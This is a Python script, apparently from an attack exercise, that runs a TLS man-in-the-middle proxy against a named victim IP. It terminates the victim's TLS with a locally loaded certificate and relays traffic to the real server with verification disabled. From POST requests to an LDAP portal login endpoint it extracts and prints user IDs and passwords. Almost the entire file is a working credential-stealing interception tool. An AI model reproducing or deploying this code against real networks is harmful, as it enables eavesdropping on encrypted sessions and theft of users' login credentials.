#!/usr/bin/env python3
import sys
import socket
import ssl
import threading
import select
import struct
import re

SO_ORIGINAL_DST = 80

# get original dest info from iptables
def get_original_dst(sock): 
    try:
        dst_info = sock.getsockopt(socket.SOL_IP, SO_ORIGINAL_DST, 16)
        # unpack the dst_info to get the port and ip
        port, raw_ip = struct.unpack_from("!2xH4s", dst_info)
        dest_ip = socket.inet_ntoa(raw_ip)
        return dest_ip, port
    except Exception as e:
        print(f"[-] Can't get original dest info: {e}")
        return None, None

def handle_connection(client_socket): # handle single TLS connection
    dest_ip, dest_port = get_original_dst(client_socket)
    
    if not dest_ip:
        client_socket.close()
        return

    print(f"TLS Connection Established: [{dest_ip}:{dest_port}]")

    # SSL Context as a MITM server for Victim
    server_ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    try:
        server_ctx.load_cert_chain(certfile="../certificates/host.crt", 
                                   keyfile="../certificates/host.key")
    except Exception as e:
        print(f"[-] Failed to load certificate: {e}")
        client_socket.close()
        return

    # SSL Context as a Client for real Server
    client_ctx = ssl.create_default_context()
    client_ctx.check_hostname = False
    client_ctx.verify_mode = ssl.CERT_NONE

    tls_client_socket = None
    tls_server_socket = None

    try:
        # TLS Handshake with Victim
        tls_client_socket = server_ctx.wrap_socket(client_socket, server_side=True)

        # create a TCP socket for real Server
        # socket.socket([family], [type] , [proto] )
        real_server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        real_server_socket.connect((dest_ip, dest_port))
        # TLS Handshake with real Server (dest_ip and dest_port)
        tls_server_socket = client_ctx.wrap_socket(real_server_socket, server_hostname=dest_ip)

        # relay traffic and steal login data
        sockets = [tls_client_socket, tls_server_socket]
        is_waiting_for_body = False

        while True:
            # i/o multiplexing for both sockets
            readable, _, _ = select.select(sockets, [], [])
            
            # socket that received data would be in readable list
            for sock in readable:
                data = sock.recv(8192)
                if not data:
                    raise Exception("Connection closed by peer")
                
                if sock is tls_client_socket:
                    try:
                        req_text = data.decode('utf-8', errors='ignore')
                        
                        # get login data from POST request
                        if "POST /portal/api/PortalLdapLogin" in req_text:
                            # print(f"recv {req_text}")
                            # HTTP Header and Body are separated by two newlines (\r\n\r\n)
                            if "\r\n\r\n" in req_text:
                                header, body = req_text.split("\r\n\r\n", 1)
                                # if body is stick together with header, extract login data
                                if body.strip():
                                    user_id, password = extract_login_data(body)
                                    if user_id and password:
                                        print(f"id: {user_id}, password: {password}")
                                # else, body would be in next packet
                                else:
                                    is_waiting_for_body = True
                            else:
                                is_waiting_for_body = True
                        # if body is in next packet
                        elif is_waiting_for_body: 
                            is_waiting_for_body = False
                            user_id, password = extract_login_data(req_text)
                            if user_id and password:
                                print(f"id: {user_id}, password: {password}")
                            
                    except Exception as e:
                        pass
                        
                    # forward the data to real server
                    tls_server_socket.sendall(data)
                    
                else:
                    tls_client_socket.sendall(data)

    except Exception as e:
        pass
    finally:
        # release resources
        if tls_client_socket:
            tls_client_socket.close()
        if tls_server_socket:
            tls_server_socket.close()
        client_socket.close()



def extract_login_data(req_text):
    id_match = re.search(r'id=([^&]+)', req_text)
    pw_match = re.search(r'pwd=([^&]+)', req_text)
    if id_match and pw_match:
        user_id = id_match.group(1)
        password = pw_match.group(1)
        return user_id, password
    return None, None

def main():
    if len(sys.argv) < 2:
        print("Usage: sudo ./attack.py <victim ip> [<interface>]")
        sys.exit(1)

    victim_ip = sys.argv[1]
    # listen to setup.sh's redirect port
    LISTEN_PORT = 8080 

    # create a TCP socket to listen for incoming connections
    # socket.socket([family] IPV4 Network, [type] TCP, [proto] 0)
    server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        # bind the socket to 8080 with all ip addresses
        server_socket.bind(('0.0.0.0', LISTEN_PORT))
        # listen for up to 100 connections
        server_socket.listen(100)
    except Exception as e:
        print(f"[-] Failed to bind port {LISTEN_PORT}: {e}")
        sys.exit(1)

    print(f"[*] MITM Server started, waiting for Victim ({victim_ip}) traffic...")

    try:
        while True:
            # create a TCP socket for Victim once it sends package
            client_socket, addr = server_socket.accept()
            # process each incoming connection in a separate thread
            client_thread = threading.Thread(target=handle_connection, args=(client_socket,))
            client_thread.daemon = True
            client_thread.start()
            
    except KeyboardInterrupt:
        print("\n[*] MITM Server closed")
    finally:
        server_socket.close()

if __name__ == "__main__":
    main()
